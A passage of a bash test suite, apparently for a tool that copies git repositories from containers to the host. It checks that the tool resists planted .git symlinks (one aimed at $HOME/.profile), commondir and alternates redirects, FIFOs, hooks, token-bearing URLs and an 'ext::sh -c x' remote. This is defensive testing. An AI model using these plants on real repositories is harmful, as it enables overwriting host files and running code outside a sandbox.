  g "$O" lfs install --local --skip-smudge --force; make
  is "lfs_local: with --skip-smudge they are pointers, as in the original, and nothing is said" "0 version " "$RC $(cut -d' ' -f1 "$C/1.bin" | head -n 1) $(grep -v 'pointers in the copy' "$TMP/err")"
else skip "lfs_real: no git-lfs here"; fi

number() { if stat -c '%d %i' / >/dev/null 2>&1; then stat -c '%d %i' "$1"; else stat -f '%d %i' "$1"; fi; }

# ── What a container can plant ───────────────────────────────────────────────

# Most of .git is writable in a container, and a link that is left there names a place
# on the host. Each thing the script reads is such a link here, to something outside
# with a word in it that must not turn up.
# plant <git directory> <file or folder>…: puts a link in the place of each; a folder,
# which ends in a /, holds a file that is a sound ref as well.
plant() {
  local gd="$1" f out; shift
  for f in "$@"; do
    out="$OUTSIDE/$(( ++PLANTED ))"; mkdir -p "$gd/$(dirname "$f")"
    if [[ "$f" == */ ]]; then mkdir "$out"; printf '%s\n' "$at" > "$out/LEAK-name"; printf 'LEAK in %s\n' "$f" > "$out/LEAK-file"
    else printf 'LEAK in %s\n' "$f" > "$out"; fi
    [[ "$f" != packed-refs ]] || printf '%s refs/tags/LEAK-packed\n' "$at" > "$out"
    [[ "$f" != config.worktree ]] || printf '[user]\n\tname = LEAK\n' > "$out"
    mv "$gd/${f%/}" "$out.was" 2>/dev/null; ln -s "$out" "$gd/${f%/}"
  done
}
PLANTED=0
# swept <what> <path as it is said>…: nothing of it is in the copy, and each is said.
swept() {
  local what="$1" f missing=""; shift
  is "$what: nothing of it is in the copy" "0 " "$RC $(leaks | tr '\n' ' ')"
  for f in "$@"; do grep -q "^WARNING:.*${f%/}" "$TMP/err" || missing+=" $f"; done
  is "$what: each is said" "" "$missing"
}
# Of these nothing is wanted that a link leads to; without the others there is no copy.
spare=(info/exclude info/attributes info/sparse-checkout lfs/objects/ab/ lfs/objects/cd/ef/ git-crypt/keys/)
needed=(packed-refs shallow index sharedindex.0 config.worktree refs/tags/one refs/tags/many/ refs/remotes/origin/more/ refs/tags/ refs/ objects/ab/ objects/info/ objects/pack/ objects/ config)
world lib0; clone "$TMP/remote/lib0.git" "$OUTSIDE/fork"; commit_in "$OUTSIDE/fork" private.txt LEAK; private="$(git -C "$OUTSIDE/fork" rev-parse HEAD)"; printf 'LEAK\n' > "$OUTSIDE/fork/its.env"; at="$(git -C "$O" rev-parse HEAD)"
# swept_world <name>: an original with loose refs and a submodule lib with loose refs.
swept_world() {
  local gd
  world "$1"; g "$O" submodule add -q "$TMP/remote/lib0.git" lib; g "$O" commit -qm lib; g "$O" push -q origin main; printf 'x\n' > "$O/its.env"
  for gd in "$O/.git" "$O/.git/modules/lib"; do
    printf '%s\n' "$(git --git-dir="$gd" rev-parse origin/main)" > "$TMP/main"; rm -f "${gd:?}/packed-refs"; mkdir -p "$gd/refs/remotes/origin"; mv "$TMP/main" "$gd/refs/remotes/origin/main"
    git config --file "$gd/config" extensions.worktreeConfig true
  done
}
swept_world sweep_spare; plant "$O/.git" "${spare[@]}"; plant "$O/.git/modules/lib" "${spare[@]}"
make
swept "sweep: single things of .git, here and in a submodule"
stands "sweep: single things of .git, here and in a submodule" 'HEAD|.|main' 'HEAD|lib|-'
is "sweep: the rest is there" "x a.txt" "$(cat "$C/its.env") $(cat "$C/lib/a.txt")"
is "sweep: they are said on one line" "1 1" "$(wc -l < "$TMP/err" | tr -d ' ') $(grep -c "^WARNING: links in the original's git directory are not followed.*\.git/.* and 11 more$" "$TMP/err")"
swept_world sweep_whole; plant "$O/.git" info/ lfs/ git-crypt/ hooks/; plant "$O/.git/modules/lib" info/ lfs/ git-crypt/ hooks/
make
swept "sweep: whole folders of .git, here and in a submodule"
stands "sweep: whole folders of .git, here and in a submodule" 'HEAD|.|main' 'HEAD|lib|-'
is "sweep: they are said on one line, too" "1 1" "$(wc -l < "$TMP/err" | tr -d ' ') $(grep -c "^WARNING: links in the original's git directory are not followed.*\.git/.* and 7 more$" "$TMP/err")"
for gd in .git .git/modules/lib; do for f in "${needed[@]}"; do
  swept_world "sweep_$(( RUNS ))"; plant "$O/$gd" "$f"
  make
  refused "sweep: $gd/$f" 5 "" "$gd/${f%/} is a link"
done; done
# What has no name of an object's is nobody's loss: git makes the rest of objects/ anew.
swept_world sweep_no_object; for gd in "$O/.git" "$O/.git/modules/lib"; do plant "$gd" objects/info/commit-graph objects/zz/ objects/pack/pack-1.pack; done
make
swept "sweep: what is no object, in objects/"
stands "sweep: what is no object, in objects/" 'HEAD|.|main' 'HEAD|lib|-'
is "sweep: of which nothing is said" "" "$(said)"

# Without these there is no copy: its settings, its git directory, or where that keeps
# its refs and objects.
world sweep_git; mv "$O/.git" "$OUTSIDE/moved.git"; ln -s "$OUTSIDE/moved.git" "$O/.git"
make
refused "sweep: .git itself, as a link" 5 "" "gitdir:"
rm -f "${O:?}/.git"; mv "$OUTSIDE/moved.git" "$O/.git.d"; ln -s .git.d "$O/.git"; printf '.git.d\n' >> "$O/.git/info/exclude"
make
is "sweep: .git as a link that stays in the original" "0 main" "$RC $(c branch --format='%(refname:short)')"
world sweep_commondir; printf '%s\n' "$OUTSIDE/fork/.git" > "$O/.git/commondir"
make
refused "sweep: a commondir in .git" 5 "" "$(p_realdir "$O")/.git/commondir sends git to another repository, $(p_realdir "$OUTSIDE/fork")/.git, "
[[ "$(said)" == *'remove that one file, and nothing else'* && "$(said)" != *'worktree repair'* && "$(said)" != *"remove $(p_realdir "$O")/.git"* ]] && pass "sweep: what to remove is that file, and not .git with the user's branches" || fail "sweep: what to remove is that file, and not .git with the user's branches: $(said)"
rm -f "${O:?}/.git/commondir"
make
stands "sweep: after that"

# holds <commit>: whether any object folder of the copy has it.
holds() { local d; while IFS= read -r d; do GIT_OBJECT_DIRECTORY="$d" git -C "$C" cat-file -e "$1" 2>/dev/null && return 0; done < <(find "$C" -type d -name objects); return 1; }
# Five ways to have a submodule taken from a private fork that has its commit too.
world forks; for f in link common dir file folder; do g "$O" submodule add -q "$TMP/remote/lib0.git" "$f"; done; g "$O" commit -qm forks; g "$O" push -q origin main
mv "$O/.git/modules/link" "$OUTSIDE/link.was"; ln -s "$OUTSIDE/fork/.git" "$O/.git/modules/link"
printf '%s\n' "$OUTSIDE/fork/.git" > "$O/.git/modules/common/commondir"
for f in dir file folder; do mv "$O/.git/modules/$f" "$OUTSIDE/$f.was"; done
rm -f "${O:?}/dir/.git" "${O:?}/file/.git"; ln -s "$OUTSIDE/fork/.git" "$O/dir/.git"; printf 'gitdir: %s\n' "$OUTSIDE/fork/.git" > "$O/file/.git"
mv "$O/folder" "$OUTSIDE/folder.d"; ln -s "$OUTSIDE/fork" "$O/folder"; WATCH=("$OUTSIDE/fork")
make
swept "forks: a submodule that leads to another repository" 'modules/link' 'git directory is not in .git/modules.*: common and 2 more' '/folder'
holds "$private" && fail "forks: a commit of that repository's own came along" || pass "forks: nothing of that repository came along"
is "forks: they are not checked out" "" "$(find "$C"/{link,common,dir,file,folder} -mindepth 1 | head -n 5)"

# core.excludesFile is a pointer too.
world excludes_out; printf 'LEAK\n*.mine\n' > "$OUTSIDE/ignore"; g "$O" config include.path ../mine.conf; git config --file "$O/mine.conf" core.excludesFile "$OUTSIDE/ignore"
g "$O" submodule add -q "$TMP/remote/lib0.git" lib; g "$O" commit -qm lib; g "$O" push -q origin main; git config --file "$O/.git/modules/lib/config" core.excludesFile "$OUTSIDE/ignore"
make
swept "excludes_out: named by an included file, and by a submodule" "core.excludesFile.*$OUTSIDE/ignore"
g "$O" config --unset include.path; git config --file "$O/.git/modules/lib/config" --unset core.excludesFile; ln -s "$OUTSIDE/ignore" "$O/ignore.env"
g "$O" config core.excludesFile ignore.env
make
swept "excludes_out: a file in the original that is a link" 'ignore.env'
ln -s "$O/ignore.env" "$TMP/home/to.original"; g "$O" config core.excludesFile "$TMP/home/to.original"
make
swept "excludes_out: a link of the user's to such a one" 'to.original'
printf 'LEAK\n*.mine\n' > "$TMP/home/ignore"; printf 'x\n' > "$O/a.mine"
for f in "$TMP/home/ignore" "$(cd "$O" && f=; d="$PWD"; while [[ ! "$d" -ef "$TMP" ]]; do f+=../; d="${d%/*}"; done; printf '%shome/ignore' "$f")"; do
  g "$O" config core.excludesFile "$f"
  make
  swept "excludes_out: a file outside that .git/config names" 'core.excludesFile'
  no_file "excludes_out: so what it hides stays out" a.mine
done

# As many as anybody can make, round in a circle or not, are one line.
world too_many; mkdir -p "$O/.git/git-crypt/keys"; printf 'key\n' > "$O/.git/git-crypt/keys/key"; ln -s . "$O/.git/git-crypt/keys/self"; ln -s ../.. "$O/.git/git-crypt/keys/up"; for (( i = 0; i < 400; i++ )); do ln -s key "$O/.git/git-crypt/keys/$i"; done
make
stands "too_many: 402 links"
is "too_many: what lies beside them is there, and one line is said" "key keys keys/key 1 1" "$(cat "$C/.git/git-crypt/keys/key") $(cd "$C/.git/git-crypt" && find . -mindepth 1 | LC_ALL=C sort | sed 's,^\./,,' | tr '\n' ' ')$(wc -l < "$TMP/err" | tr -d ' ') $(grep -c ' and 401 more$' "$TMP/err")"

# A pipe in the place of a file, or named by a submodule's settings, and a device.
world pipes; g "$O" submodule add -q "$TMP/remote/lib0.git" lib; g "$O" commit -qm lib; g "$O" push -q origin main; mkfifo "$TMP/pipe"; mkdir -p "$O/.git/git-crypt/keys"
for f in .git/info/attributes .git/git-crypt/keys/pipe .git/modules/lib/packed-refs.x; do mkfifo "$O/$f"; done
for f in "$O/.git/config" "$O/.git/modules/lib/config"; do git config --file "$f" include.path "$TMP/pipe"; git config --file "$f" --add include.path /dev/ptmx; done
make
stands "pipes: in .git, and settings here and in a submodule that include one" 'HEAD|.|main' 'HEAD|lib|-'
for f in info/attributes git-crypt/keys/pipe; do grep -q "^WARNING:.*$f" "$TMP/err" && pass "pipes: $f is said" || fail "pipes: $f is said: $(said)"; done
is "pipes: none is in the copy" "" "$(find "$C" "$S" -type p)"
for f in index config HEAD refs/tags/x packed-refs commondir objects/pack/pack-0123456789abcdef0123456789abcdef01234567.pack; do
  world "pipes_$(( RUNS ))"; rm -f "${O:?}/.git/${f:?}"; mkfifo "$O/.git/$f"; [[ "$f" != *.pack ]] || : > "$O/.git/${f%.pack}.idx"
  LIMIT=30 make
  refused "pipes: .git/$f" 5 "" ".git/$f"
done
world pipe_git; rm -rf "${O:?}/.git"; mkfifo "$O/.git"
LIMIT=30 make
refused "pipes: .git itself" 3 not-git ""

# The list by which git takes objects from any repository of the host's, put there once the
# script has looked for it, under the names that a disk takes for its own; and a commit of
# that repository in the place of the remote's. Of objects/ nothing comes but objects.
world others_objects; commit_in "$O" secret.txt LEAK; other="$O" theirs="$(git -C "$O" rev-parse HEAD)"
for f in Alternates alternates ALTERNATES alternate$'\u017f' HTTP-alternates; do
  world "planted_$(( RUNS ))"; printf '%s\n' "$theirs" > "$O/.git/refs/remotes/origin/main"; mkdir -p "$O/.git/objects/info" "$O/.git/objects/zz" "$TMP/plants"
  for i in info/commit-graph zz/x pack/x.sh pack/tmp_pack_x AB; do printf 'x\n' > "$O/.git/objects/$i"; done
  printf '#!/usr/bin/env bash\n[[ "$*" != *" init "* ]] || printf "%%s\\n" "%s/.git/objects" > "%s/.git/objects/info/%s"\nexec "%s" "$@"\n' "$other" "$O" "$f" "$(command -v git)" > "$TMP/plants/git"; chmod +x "$TMP/plants/git"
  WAS="$PATH" CHANGED_WAS=$CHANGED FAILS_WAS=$fails; PATH="$TMP/plants:$PATH"; make >/dev/null; PATH="$WAS" CHANGED=$CHANGED_WAS fails=$FAILS_WAS      # the stub changed it
  [[ -e "$O/.git/objects/info/$f" ]] || fail "others_objects: the premise, $f was planted"
  is "others_objects: $f, planted while the copy is made, brings nothing of another repository" "5 no " "$RC $([[ -e "$C" ]] || echo no) $(leaks | head -n 3)"
  g "$O" update-ref refs/remotes/origin/main refs/heads/main; rm -f "${O:?}/.git/objects/info/${f:?}"
  WAS="$PATH" CHANGED_WAS=$CHANGED FAILS_WAS=$fails; PATH="$TMP/plants:$PATH"; make >/dev/null; PATH="$WAS" CHANGED=$CHANGED_WAS fails=$FAILS_WAS
  is "others_objects: with a commit of its own there is a copy, and nothing in objects/ but objects" "0 " "$RC $(cd "$C/.git/objects" 2>&1 && find . -type f | LC_ALL=C grep -vE '^\./[0-9a-f]{2}/[0-9a-f]*$|^\./pack/pack-[0-9a-f]*\.[a-z]*$' | head -n 3)$([[ ! -d "$C/.git/objects/zz" && ! -d "$C/.git/objects/AB" ]] || echo zz)"
done

world linked_info; rm -rf "${O:?}/.git/objects/info"; mkdir "$O/.git/infos"; ln -s ../infos "$O/.git/objects/info"
make
refused "linked_info: objects/info is a link, though into the original" 5 "" "objects/info is a link"
# What a message says to run runs in a repository that a container can have written.
world traps; g "$O" push -q origin main:other; g "$O" fetch -q; printf '#!/bin/sh\necho ssh >> "%s"\nexit 1\n' "$TMP/ran" > "$TMP/bin/ssh-no"; chmod +x "$TMP/bin/ssh-no"; printf '#!/bin/sh\nexec git-upload-pack "%s"\n' "$R" > "$TMP/bin/traps-ssh"; chmod +x "$TMP/bin/traps-ssh"; globally core.sshCommand "$TMP/bin/traps-ssh"; g "$O" config core.sshCommand "$TMP/bin/ssh-no"; g "$O" config core.hooksPath "$O/.git/hooks"; cp "$TMP/bin/spy" "$O/.git/hooks/reference-transaction"; g "$O" config remote.origin.url ssh://git@example.invalid/x.git
g "$O" push -q "$R" main:master; git -C "$O" -c core.hooksPath=/dev/null update-ref refs/remotes/origin/master origin/main; git -C "$O" -c core.hooksPath=/dev/null symbolic-ref -d refs/remotes/origin/HEAD; rm -f "${TMP:?}/ran" "${O:?}/.git/refs/remotes/origin/HEAD"
make
refused "traps: the default branch is not known" 5 "" "origin/HEAD is not set"
# Somebody puts a link there meanwhile.
printf 'mine\n' > "$TMP/victim.file"; ln -s "$TMP/victim.file" "$O/.git/refs/remotes/origin/HEAD"; advice
unspied "traps: what the message says to run starts nothing of the repository's"
is "traps: and writes nothing through a link" "mine" "$(cat "$TMP/victim.file")"
make
is "traps: it has set the default branch" "0 main" "$RC $(c branch --show-current)"
# Where nothing speaks for one of them none is named, and as it stands the command does no harm.
world trap_which; g "$O" remote set-head origin -d; g "$O" push -q origin main:trunk main:other; g "$O" fetch -q; g "$O" push -q origin :main; g "$O" remote prune origin
make
refused "traps: which of two is the default nobody says" 5 "" "The page of the repository on your git server says which it is."
advice; make
refused "traps: the command as it stands says nothing false" 5 "" "The page of the repository on your git server says which it is."
( cd "$O" && bash -c "$(sed -n 's/^  //p' "$TMP/err" | tail -n 1 | sed 's/BRANCH/trunk/')" ); make
is "traps: then the default branch is known" "0 trunk" "$RC $(c branch --show-current)"
# No password or token that stands in an address is said.
world trap_token; g "$O" remote set-head origin -d; g "$O" push -q origin main:trunk main:other; g "$O" fetch -q; g "$O" push -q origin :main; g "$O" remote prune origin
git config --file "$O/.git/config" remote.origin.url "https://me:SECRET%40x@example.invalid/a@b/c.git"
make
refused "traps: a remote with a token in its address" 5 "" "origin/HEAD is not set"
[[ "$(said)" != *SECRET* && "$(said)" != *me:* ]] && pass "traps: which is not said" || fail "traps: which is not said: $(said)"
# The first setting is the one that is named.
world token_in_a_key; { printf '[url "https://me:SECRET@example.invalid/"]\n\tinsteadOf = x:\n[http "https://SECRET@example.invalid/"]\n\textraHeader = x\n'; cat "$O/.git/config"; } > "$TMP/with_tokens"; cat "$TMP/with_tokens" > "$O/.git/config"
for f in '' one; do [[ -z "$f" ]] || git config --file "$O/.git/config" --unset "url.https://me:SECRET@example.invalid/.insteadOf"; make_bare; is "traps: nor in the name of a setting $f" "0 0 1" "$RC $(grep -c SECRET "$TMP/err") $(grep -c 'the setting \(url\|http\)\.https://example\.invalid/\.' "$TMP/err")"; done
# Nor what stands behind the program of a filter.
world secret_in_a_filter; g "$O" config filter.pw.smudge 'PW=SECRET1 sed s/@PW@/SECRET2/'; commit_in "$O" .gitattributes '*.pw filter=pw'; commit_in "$O" b.pw '@PW@'; g "$O" push -q origin main
make
is "traps: of a filter only its program is said" "0 0 1" "$RC $(grep -c SECRET "$TMP/err") $(grep -c "^NOTE: the filter pw did not run, since the repository's own settings name its program, .*: sed, and what stands behind it\. " "$TMP/err")"
# Where a branch or tag names what is not there.
world object_gone; g "$O" tag -am x gone; i="$(git -C "$O" rev-parse gone)"; rm -f "${O:?}/.git/objects/${i:0:2}/${i:2}"
make
refused "object_gone: a tag whose object is missing" 5 "" "An object that one of them needs can be missing in the original. Clone it anew beside this one, "
[[ "$(said)" == *"$i"* ]] && pass "object_gone: and which it is" || fail "object_gone: and which it is: $(said)"
# An older commit alone is no reason to have no copy.
world history_gone; commit_in "$O" b.txt; i="$(git -C "$O" rev-parse HEAD)"; commit_in "$O" c.txt; g "$O" push -q origin main; rm -f "${O:?}/.git/objects/${i:0:2}/${i:2}"
make
is "history_gone: the copy has the files, and it is said" "0 c.txt 1" "$RC $(cat "$C/c.txt") $(grep -c "^WARNING: the history does not go back to its start from each branch and tag: .* git says: \"[^\"\\\\]*[0-9a-f]\{40\}[^\"\\\\]*\"\$" "$TMP/err")"
# .git that leads elsewhere: first of all what to do if it is not the user's.
world trap_git; mv "$O/.git" "$OUTSIDE/trap.git"; ln -s "$OUTSIDE/trap.git" "$O/.git"
make
refused "traps: .git as a link" 5 "" "a container can have made that. Clone it anew beside this one, "
is "traps: and nobody is told to remove .git" 0 "$(grep -c 'remove' "$TMP/err")"
rm -f "${O:?}/.git"; printf 'gitdir: %s\n' "$OUTSIDE/trap.git" > "$O/.git"
make
refused "traps: .git as a file" 5 "" " container can have written that. Clone it anew beside this one, "
rm -f "${O:?}/.git"; mkdir "$O/g"; printf 'gitdir: g\n' > "$O/.git"; cp "$OUTSIDE/trap.git/HEAD" "$O/g/"; printf '%s\n' "$OUTSIDE/trap.git" > "$O/g/commondir"
make
refused "traps: a commondir" 5 "" " container can have written that. Clone it anew beside this one, "
# The NOTE shows what it says to read, on one line.
world shown; commit_in "$O" .gitattributes '*.up filter=up'; commit_in "$O" b.up small; g "$O" push -q origin main; g "$O" config filter.up.smudge $'t\e[2Kr a-z A-Z; echo\nsecond'
make
is "shown: the program of a filter that did not run is in the NOTE, without what a terminal obeys" "1 1" "$(grep -c '^NOTE: the filter up did not run.*: "t?\[2Kr", and what stands behind it\. Read that first' "$TMP/err") $(wc -l < "$TMP/err" | tr -d ' ')"

# A submodule's name is a path in .git/modules, and the branch chooses it. One that leads
# through what another submodule has there, its hooks for one, with a link among them, would
# have the script write where that leads.
names_into() {  # <world> <first name> <second name> <link in .git/modules>: both submodules in use
  world "$1"; for f in one two; do clone "$TMP/remote/lib0.git" "$O/$f"; g "$O" update-index --add --cacheinfo "160000,$(git -C "$O/$f" rev-parse HEAD),$f"; done
  git config --file "$O/.gitmodules" "submodule.$2.path" one; git config --file "$O/.gitmodules" "submodule.$3.path" two; for f in "$2" "$3"; do git config --file "$O/.gitmodules" "submodule.$f.url" "$TMP/remote/lib0.git"; g "$O" config "submodule.$f.url" "$TMP/remote/lib0.git"; done
  g "$O" add .gitmodules; g "$O" commit -qm names; g "$O" push -q origin main; mkdir -p "$O/.git/modules" "$OUTSIDE/names/objects"; mv "$O/one/.git" "$O/.git/modules/one"; printf 'gitdir: ../.git/modules/one\n' > "$O/one/.git"
  printf 'theirs\n' | tee "$OUTSIDE/names/config" > "$OUTSIDE/names/objects/x"; mkdir -p "$O/.git/modules/one/${4%/*}"; ln -s "$OUTSIDE/names" "$O/.git/modules/one/$4"; WATCH=("$OUTSIDE/names")
}
for f in 'a|a/hooks/lib' 'a/hooks/lib|a' 'a|a//hooks/lib' 'a|a/./hooks/lib' 'a|A/hooks/lib'; do
  [[ "$f" != *A* || "$TMP/bin" -ef "$TMP/BIN" ]] || continue             # two names on this disk
  names_into "names_$(( RUNS ))" "${f%|*}" "${f#*|}" hooks/lib
  make
  is "names_into: $f: nothing outside is touched" "theirs theirs ./config ./objects ./objects/x" "$(cat "$OUTSIDE/names/config" "$OUTSIDE/names/objects/x" 2>&1 | tr '\n' ' ')$(cd "$OUTSIDE/names" && find . -mindepth 1 | LC_ALL=C sort | tr '\n' ' ' | sed 's/ $//')"
  is "names_into: $f: there is a copy, and what is not in it is said" "0 1" "$RC $(grep -c '^WARNING: submodules are not in the copy whose name is not plain.*: \(one\|two\)$' "$TMP/err")"
  mv "$OUTSIDE/names" "$OUTSIDE/names.$RUNS"
done
# A folder that is there where the second would have its own, with a link in it: the settings
# that a container has written would go through that, and the user's shell reads them.
world names_profile; for f in one two; do clone "$TMP/remote/lib0.git" "$O/$f"; g "$O" update-index --add --cacheinfo "160000,$(git -C "$O/$f" rev-parse HEAD),$f"; done; mkdir -p "$O/.git/modules"
for f in one:a two:a/hooks/lib; do git config --file "$O/.gitmodules" "submodule.${f#*:}.path" "${f%:*}"; git config --file "$O/.gitmodules" "submodule.${f#*:}.url" "$TMP/remote/lib0.git"; g "$O" config "submodule.${f#*:}.url" "$TMP/remote/lib0.git"; done
mv "$O/one/.git" "$O/.git/modules/a"; mkdir -p "$O/.git/modules/a/hooks"; mv "$O/two/.git" "$O/.git/modules/a/hooks/lib"; g "$O" add .gitmodules; g "$O" commit -qm two; g "$O" push -q origin main
printf 'mine\n' > "$HOME/.profile"; mv "$O/.git/modules/a/hooks/lib/config" "$O/.git/modules/a/hooks/lib/config.was"; ln -s "$HOME/.profile" "$O/.git/modules/a/hooks/lib/config"
for f in link file; do
  [[ "$f" == link ]] || { rm -f "${O:?}/.git/modules/a/hooks/lib/config"; mv "$O/.git/modules/a/hooks/lib/config.was" "$O/.git/modules/a/hooks/lib/config"; }
  make
  stands "names_into: a git directory among another's hooks, its settings a $f" 'HEAD|.|main' 'HEAD|one|-'
  # The link is one among the other's hooks as well.
  is "names_into: which is said, and nobody's file is written to" "$([[ "$f" == link ]] && echo 4 || echo 3) 1 1 mine" "$(wc -l < "$TMP/err" | tr -d ' ') $(grep -c "^WARNING: not among the container's hooks, since git on the host, or another version control, would have taken a folder there for a repository: " "$TMP/err") $(grep -c '^WARNING: submodules are not in the copy whose name is not plain.*: two$' "$TMP/err") $(cat "$HOME/.profile")"
done; rm -f "${HOME:?}/.profile"
# A name that is plain, but too long for a folder, or for a path in the copy; and a .gitmodules
# that git cannot read.
world long_name; f="$(getconf PATH_MAX /)"; clone "$TMP/remote/lib0.git" "$O/lib"; i="$(printf '%0240d' 0)"; n="x"; while (( ${#n} + ${#O} + 90 < f )); do n+="/$(printf '%050d' 0)"; done
for i in "$i" "$n"; do
  git config --file "$O/.gitmodules" "submodule.$i.path" lib; git config --file "$O/.gitmodules" "submodule.$i.url" "$TMP/remote/lib0.git"; g "$O" config "submodule.$i.url" "$TMP/remote/lib0.git"; g "$O" update-index --add --cacheinfo "160000,$(git -C "$O/lib" rev-parse HEAD),lib"; g "$O" add .gitmodules; g "$O" commit -qm lib; g "$O" push -q origin main
  make
  stands "long_name: of a submodule, ${#i} letters"
  is "long_name: which is said" 1 "$(grep -c '^WARNING: submodules are not in the copy whose name is not plain.* or too long, .*: lib$' "$TMP/err")"
  rm -f "${O:?}/.gitmodules"
done
printf 'x[\n' > "$O/.gitmodules"; g "$O" add .gitmodules; git -C "$O" commit -qm broken; g "$O" push -q origin main
make
is "long_name: a .gitmodules that git cannot read" "0 1" "$RC $(grep -c "^WARNING: submodules are not in the copy, since the branch's .gitmodules is not there, cannot be read or names none. They are: lib$" "$TMP/err")"
# The hooks come all the same for a container, in a submodule too, but no links among them.
world module_hooks; g "$O" submodule add -q "$TMP/remote/lib0.git" lib; g "$O" commit -qm lib; g "$O" push -q origin main; for f in .git .git/modules/lib; do printf '#!/bin/sh\n' > "$O/$f/hooks/pre-push"; ln -s pre-push "$O/$f/hooks/pre-commit"; mkdir "$O/$f/hooks/more"; printf 'x\n' > "$O/$f/hooks/more/x"; ln -s "$O/a.txt" "$O/$f/hooks/more/y"; done
make
is "names_into: hooks come, here and in a submodule, and no links" "0 0 more/x pre-push" "$RC $(find "$C/.git" "$S" -type l | wc -l | tr -d ' ') $(cd "$S/hooks" && find . "$S/modules/lib/hooks" -type f ! -name '*.sample' | sed 's,^.*/hooks/,,; s,^\./,,' | LC_ALL=C sort -u | tr '\n' ' ' | sed 's/ $//')"
is "names_into: which hook does not run is said" 1 "$(grep -c '^WARNING: hooks that are links do not run.*: \(more/y\|pre-commit\) and 3 more$' "$TMP/err")"
# No remote has its address in the copy's own settings, whatever its form: git would write the names
# of a server's branches into .git/FETCH_HEAD, in whose place an agent can have put a link; and for a
# repository on this machine, as one among the branch's files, it runs the hooks there.
world pushes; for f in tools/srv up gone; do mkdir -p "$O/$f"/{objects,refs,hooks}; printf 'ref: refs/heads/main\n' > "$O/$f/HEAD"; printf '[core]\n\tbare = true\n\trepositoryformatversion = 0\n' > "$O/$f/config"; : > "$O/$f/objects/keep"; : > "$O/$f/refs/keep"; cp "$TMP/bin/spy" "$O/$f/hooks/pre-receive"; chmod 755 "$O/$f/hooks/pre-receive"; done
g "$O" add -f .; g "$O" commit -qm servers; g "$O" submodule add -q "$TMP/remote/lib0.git" lib; g "$O" commit -qm lib; g "$O" push -q origin main; cp "$O/.git/config" "$TMP/pushes.config"; cp "$O/.git/modules/lib/config" "$TMP/pushes.lib"; cp -Rp "$O/tools/srv" "$TMP/shared.git"
pushed() {  # <remote>…: commits in the copy as an editor would, and pushes
  local r; rm -f "${TMP:?}/ran"; printf 'x\n' >> "$C/a.txt"
  ( export GIT_CONFIG_GLOBAL=/dev/null; git -C "$C" commit -qam x; git -C "$C" push -q; for r in "$@"; do git -C "$C" push -q "$r" "HEAD:refs/heads/x$RUNS"; done ) >/dev/null 2>&1
}
urls() { git config --file "$1" --get-regexp '^remote\..*url$' | sed 's/^[^ ]* //' | LC_ALL=C sort -u | tr '\n' ' ' | sed 's/ $//'; }
while IFS='|' read -r there f; do for i in url pushurl; do
  cp "$TMP/pushes.config" "$O/.git/config"; cp "$TMP/pushes.lib" "$O/.git/modules/lib/config"; g "$O" config remote.origin.url "$f"; g "$O" config "remote.origin.$i" "$f"; g "$O" config remote.up.url "$f"; g "$O" config --add remote.up.url "$f"; git config --file "$O/.git/modules/lib/config" remote.origin.url "$f"
  make
  is "pushes: ${f/"$TMP"/…} as origin's $i: not there, and nothing is said" "0 $NOWHERE$there $NOWHERE$there " "$RC $(urls "$C/.git/config") $(urls "$C/.git/modules/lib/config") $(grep -v '^WARNING: the branch, as it is on this machine, has folders' "$TMP/err")"
  is "pushes: and a container has it" "$f $f" "$(s "remote.origin.$i") $(git config --file "$S/modules/lib/config" remote.origin.url)"
done; done <<FORMS
|https://example.invalid/x.git
|https://me:token@example.invalid/x.git
|git@example.invalid:x.git
|ssh://git@example.invalid:2222/x.git
/a-folder|$TMP/shared.git
/a-folder|file://$TMP/shared.git
/a-folder|./tools/srv
/a-folder|ext::sh -c x
FORMS
cp "$TMP/pushes.config" "$O/.git/config"; cp "$TMP/pushes.lib" "$O/.git/modules/lib/config"
for f in ./tools/srv "$O/tools/srv" "$TMP/shared.git"; do
  g "$O" config remote.origin.url "$f"; g "$O" config remote.up.url "$f"; g "$O" config remote.gone.fetch '+refs/heads/*:refs/remotes/gone/*'
  make; pushed origin up gone
  unspied "pushes: ${f/"$TMP"/…}: a push from the copy on the host runs nothing"
done
mounted; pushed; is "pushes: the premise, such an address runs one" 1 "$([[ -s "$TMP/ran" ]] && echo 1)"; rm -f "${TMP:?}/ran"
cp "$TMP/pushes.config" "$O/.git/config"; make; mounted; printf 'x\n' >> "$C/a.txt"; g "$C" commit -qam x; g "$C" push -q
is "pushes: from a container a push reaches origin" "$(c rev-parse HEAD)" "$(git -C "$R" rev-parse main)"
# git opens .git/FETCH_HEAD before it asks a remote, and empties it.
printf 'two lines\nof his own\n' > "$TMP/his"; make; printf 'x\n' >> "$C/a.txt"; g "$C" commit -qam mine
for f in "$C/.git" "$C/.git/modules/lib"; do ln -s "$TMP/his" "$f/FETCH_HEAD"; done
for f in fetch 'fetch origin' 'fetch --all' 'pull --ff-only' 'remote update' 'fetch --recurse-submodules' 'submodule foreach git fetch'; do git -C "$C" $f </dev/null >/dev/null 2>&1; done
is "pushes: no fetch on the host writes through a link in the place of FETCH_HEAD" "two lines of his own" "$(tr '\n' ' ' < "$TMP/his" | sed 's/ $//')"
is "pushes: and how far it is from origin is there" "## main...origin/main [ahead 1]" "$(git -C "$C" status -sb | head -n 1)"
# The container's settings are mounted over this file, and gone from there where git puts another in
# its place, as for the upstream of a new branch.
settled() { ls -i "$1" | awk '{ print $1 }'; cksum < "$1"; }
for f in x y z; do g "$C" update-ref "refs/remotes/origin/$f" HEAD; done; is_now="$(settled "$C/.git/config")"
g "$C" switch -q x; g "$C" switch -q -c y origin/y; g "$C" checkout -q z; g "$C" switch -q main
is "pushes: a new branch from one of origin's leaves the settings as they are, to the byte" "$is_now" "$(settled "$C/.git/config")"
mounted; g "$C" fetch -q; is "pushes: the premise, one from a container writes there" 1 "$(grep -c 'branch .main. of' "$TMP/his")"
# A setting that names no program can still make an ordinary push delete a branch, or a fetch
# write over the user's own.
g "$O" config remote.origin.url https://example.invalid/x.git; cp "$O/.git/config" "$TMP/pushes.config"
